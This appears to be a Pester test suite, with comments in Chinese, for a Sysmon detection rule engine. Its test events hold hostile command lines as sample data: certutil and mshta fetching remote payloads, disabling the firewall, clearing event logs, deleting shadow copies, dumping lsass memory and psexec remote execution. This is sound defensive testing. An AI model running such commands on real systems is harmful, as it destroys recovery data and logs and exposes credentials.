#Requires -Version 5.1
<#
.SYNOPSIS
    规则引擎 Pester 测试套件（Pester 3.4 / 4.x 兼容）。

.DESCRIPTION
    覆盖对象：
      · R1–R16 行为规则的命中与不命中（正反样例）
      · 免疫耐受白名单压制
      · R5 上下文白名单（开发目录放行 / Startup 仍告警）
      · 速率限制（同维度超阈值后静默 + 一条汇总）

    运行方式见同目录 Run-Tests.ps1。
#>
$ErrorActionPreference = 'Continue'

$here = Split-Path -Parent $MyInvocation.MyCommand.Path
$root = Split-Path -Parent $here
$collector = Join-Path $root 'computer\Sysmon-Collector.ps1'

# 只加载函数，不执行主流程
. $collector -LoadOnly

# 空免疫耐受（不做压制），用于规则命中测试
$noImmune = [pscustomobject]@{ processNames = @(); paths = @(); cmdlinePatterns = @() }

function New-Ev {
    param(
        [string]$Image = '',
        [string]$ParentImage = '',
        [string]$Cmd = '',
        [string]$Target = '',
        [string]$Loaded = '',
        [string]$Port = '',
        [string]$Ip = '',
        [string]$TargetObject = ''
    )
    return [pscustomobject]@{
        TimeCreated     = Get-Date
        Image           = $Image
        ParentImage     = $ParentImage
        CommandLine     = $Cmd
        TargetFilename  = $Target
        ImageLoaded     = $Loaded
        DestinationPort = $Port
        DestinationIp   = $Ip
        TargetObject    = $TargetObject
        ProcessId       = '1000'
        ParentProcessId = '900'
    }
}

function Get-RuleIds {
    param($Ev, $Immune = $null)
    $hits = Invoke-RuleEngine -Event $Ev -Immune $Immune
    return @($hits | ForEach-Object { $_.rule })
}

Describe 'Sysmon 规则引擎：命中检测' {

    It 'R1：Office 派生 PowerShell 应命中' {
        $ev = New-Ev -ParentImage 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE' `
            -Image 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' -Cmd 'powershell.exe'
        ((Get-RuleIds $ev $noImmune) -contains 'R1') | Should Be $true
    }

    It 'R1：正常 explorer 启动记事本不应命中' {
        $ev = New-Ev -ParentImage 'C:\Windows\explorer.exe' -Image 'C:\Windows\System32\notepad.exe' -Cmd 'notepad.exe'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R1') | Should Be $true
    }

    It 'R2：编码命令行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'powershell -enc SQBFAFgA'
        ((Get-RuleIds $ev $noImmune) -contains 'R2') | Should Be $true
    }

    It 'R3：下载执行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'certutil -urlcache -split -f http://example.invalid/a.exe a.exe'
        ((Get-RuleIds $ev $noImmune) -contains 'R3') | Should Be $true
    }

    It 'R4：计划任务创建应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\schtasks.exe' -Cmd 'schtasks /create /tn t /tr c:\x.exe /sc onlogon'
        ((Get-RuleIds $ev $noImmune) -contains 'R4') | Should Be $true
    }

    It 'R5：Startup 目录落盘 exe 应命中' {
        $ev = New-Ev -Target 'C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.exe'
        ((Get-RuleIds $ev $noImmune) -contains 'R5') | Should Be $true
    }

    It 'R5：开发临时目录落盘应被上下文白名单放行' {
        $ev = New-Ev -Target 'C:\Users\u\AppData\Local\Temp\build\a.exe'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R5') | Should Be $true
    }

    It 'R6：非系统进程连非常规端口应命中' {
        $ev = New-Ev -Image 'C:\Users\u\x.exe' -Port '4444' -Ip '1.2.3.4'
        ((Get-RuleIds $ev $noImmune) -contains 'R6') | Should Be $true
    }

    It 'R7：从临时目录加载 DLL 应命中' {
        $ev = New-Ev -Loaded 'C:\Users\u\AppData\Local\Temp\h.dll'
        ((Get-RuleIds $ev $noImmune) -contains 'R7') | Should Be $true
    }

    It 'R8：关闭防火墙应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'netsh advfirewall set allprofiles state off'
        ((Get-RuleIds $ev $noImmune) -contains 'R8') | Should Be $true
    }

    It 'R9：清除事件日志应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'wevtutil cl System'
        ((Get-RuleIds $ev $noImmune) -contains 'R9') | Should Be $true
    }

    It 'R10：删除卷影副本应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'vssadmin delete shadows /all /quiet'
        ((Get-RuleIds $ev $noImmune) -contains 'R10') | Should Be $true
    }

    It 'R11：账号侦察应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'net user administrator'
        ((Get-RuleIds $ev $noImmune) -contains 'R11') | Should Be $true
    }

    It 'R12：凭据转储工具应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'procdump -ma 1 lsass'
        ((Get-RuleIds $ev $noImmune) -contains 'R12') | Should Be $true
    }

    It 'R13：远程执行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'psexec \\host cmd'
        ((Get-RuleIds $ev $noImmune) -contains 'R13') | Should Be $true
    }

    It 'R14：白名单程序代理执行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'mshta http://example.invalid/a.hta'
        ((Get-RuleIds $ev $noImmune) -contains 'R14') | Should Be $true
    }

    It 'R14：WPS 反注册自身壳扩展（qingnse64.dll）不应命中' {
        $ev = New-Ev -Image 'C:\Windows\SysWOW64\regsvr32.exe' -Cmd 'regsvr32 /s /u /n /i:qingdriveshellext*extraParams:abc "C:\Users\x\AppData\Local\Kingsoft\WPS Office\qingnse64.dll"'
        ((Get-RuleIds $ev $noImmune) -contains 'R14') | Should Be $false
    }

    It 'R15：隐藏属性/时间戳伪装应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'attrib +h +s c:\x'
        ((Get-RuleIds $ev $noImmune) -contains 'R15') | Should Be $true
    }

    It 'R16：注册表 Run 键写入应命中' {
        $ev = New-Ev -TargetObject 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater'
        ((Get-RuleIds $ev $noImmune) -contains 'R16') | Should Be $true
    }

    It 'R16：Winlogon Shell 篡改应命中' {
        $ev = New-Ev -TargetObject 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell'
        ((Get-RuleIds $ev $noImmune) -contains 'R16') | Should Be $true
    }

    It 'R16：普通注册表写入不应命中' {
        $ev = New-Ev -TargetObject 'HKLM\SOFTWARE\Contoso\Settings\Theme'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R16') | Should Be $true
    }
}

Describe '免疫耐受（白名单压制）' {

    It '白名单内的进程名应被压制，不产生告警' {
        $immune = [pscustomobject]@{
            processNames    = @('Code')
            paths           = @('C:\Program Files\Microsoft VS Code\')
            cmdlinePatterns = @()
        }
        $ev = New-Ev -Image 'C:\Program Files\Microsoft VS Code\Code.exe' -Cmd 'powershell -enc AAAA'
        (Get-RuleIds $ev $immune).Count | Should Be 0
    }

    It '白名单外的高危行为不应被压制' {
        $immune = [pscustomobject]@{ processNames = @('Code'); paths = @(); cmdlinePatterns = @() }
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'schtasks /create /tn t /tr c:\x.exe'
        ((Get-RuleIds $ev $immune) -contains 'R4') | Should Be $true
    }
}

Describe '速率限制（防刷屏）' {

    It '同一父进程 5 分钟内超过 10 次应进入静默' {
        $script:RateState = @{}
        $script:RateMuted = @{}
        $script:Stats.rateLimited = 0

        $muted = 0
        $summaries = 0
        for ($i = 0; $i -lt 14; $i++) {
            $a = [pscustomobject]@{
                ts = Get-Date; rule = 'R5'; ruleName = '敏感目录落盘'; level = 'medium'
                technique = 'T1547.001'; image = 'x.exe'; parent = 'C:\Windows\System32\cmd.exe'
                target = ''; detail = 'test'
            }
            $r = Test-RateLimited -Alert $a
            if ($r -is [hashtable]) {
                if ($r.mute) { $muted++ }
                if ($r.summary) { $summaries++ }
            }
        }
        $muted | Should BeGreaterThan 0
        $summaries | Should Be 1
    }
}

Describe '注入与篡改检测（R17–R19）' {

    It 'R17：临时目录进程向 lsass 注入远程线程应命中' {
        $ev = New-Ev -Image 'C:\Users\u\AppData\Local\Temp\x.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Users\u\AppData\Local\Temp\x.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\lsass.exe' -Force
        ((Get-RuleIds $ev $noImmune) -contains 'R17') | Should Be $true
    }

    It 'R17：系统组件之间不告警' {
        $ev = New-Ev -Image 'C:\Windows\System32\svchost.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Windows\System32\svchost.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\svchost.exe' -Force
        ((Get-RuleIds $ev $noImmune) -notcontains 'R17') | Should Be $true
    }

    It 'R18：非系统进程读取 lsass 内存应命中' {
        $ev = New-Ev -Image 'C:\Users\u\a.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Users\u\a.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\lsass.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName GrantedAccess -NotePropertyValue '0x1410' -Force
        ((Get-RuleIds $ev $noImmune) -contains 'R18') | Should Be $true
    }

    It 'R18：系统服务访问 lsass 不告警' {
        $ev = New-Ev -Image 'C:\Windows\System32\svchost.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Windows\System32\svchost.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\lsass.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName GrantedAccess -NotePropertyValue '0x1410' -Force
        ((Get-RuleIds $ev $noImmune) -notcontains 'R18') | Should Be $true
    }

    It 'R19：进程映像被替换应命中' {
        $ev = New-Ev -Image 'C:\Windows\explorer.exe'
        Add-Member -InputObject $ev -NotePropertyName TamperType -NotePropertyValue 'Image is replaced' -Force
        ((Get-RuleIds $ev $noImmune) -contains 'R19') | Should Be $true
    }

    It 'R19：普通进程创建不告警' {
        $ev = New-Ev -Image 'C:\Windows\System32\notepad.exe'
        Add-Member -InputObject $ev -NotePropertyName TamperType -NotePropertyValue '' -Force
        ((Get-RuleIds $ev $noImmune) -notcontains 'R19') | Should Be $true
    }
}
